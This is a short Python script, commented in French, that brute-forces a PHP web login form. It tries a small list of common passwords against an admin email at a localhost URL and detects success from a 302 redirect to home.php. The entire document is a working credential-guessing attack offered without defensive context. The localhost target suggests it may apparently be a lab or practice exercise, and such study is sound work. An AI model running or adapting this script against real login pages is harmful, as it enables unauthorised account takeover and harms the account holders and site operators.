
import requests

# Configuration
url = "http://localhost/home.php"  # URL du formulaire de connexion
email = "admin@example.com"  # Email à tester
wordlist = ["admin", "password", "123456", "PHP", "test"]  # Liste de mots de passe à tester
session = requests.Session()

def try_login(password):
    # Données envoyées au formulaire
    payload = {"email": email, "password": password}
    # Envoie la requête POST sans suivre les redirections
    response = session.post(url, data=payload, allow_redirects=False)
    # Vérifie si la réponse est une redirection (status 302) vers home.php
    return response.status_code == 302 and "home.php" in response.headers.get("Location", "")

def main():
    print(f"Début du brute-force pour {email}")
    for password in wordlist:
        print(f"Test du mot de passe : {password}")
        if try_login(password):
            print(f"Succès ! Mot de passe trouvé : {password}")
            return
        else:
            print(f"Échec : {password}")
    print("Mot de passe non trouvé dans la liste.")

if __name__ == "__main__":
    main()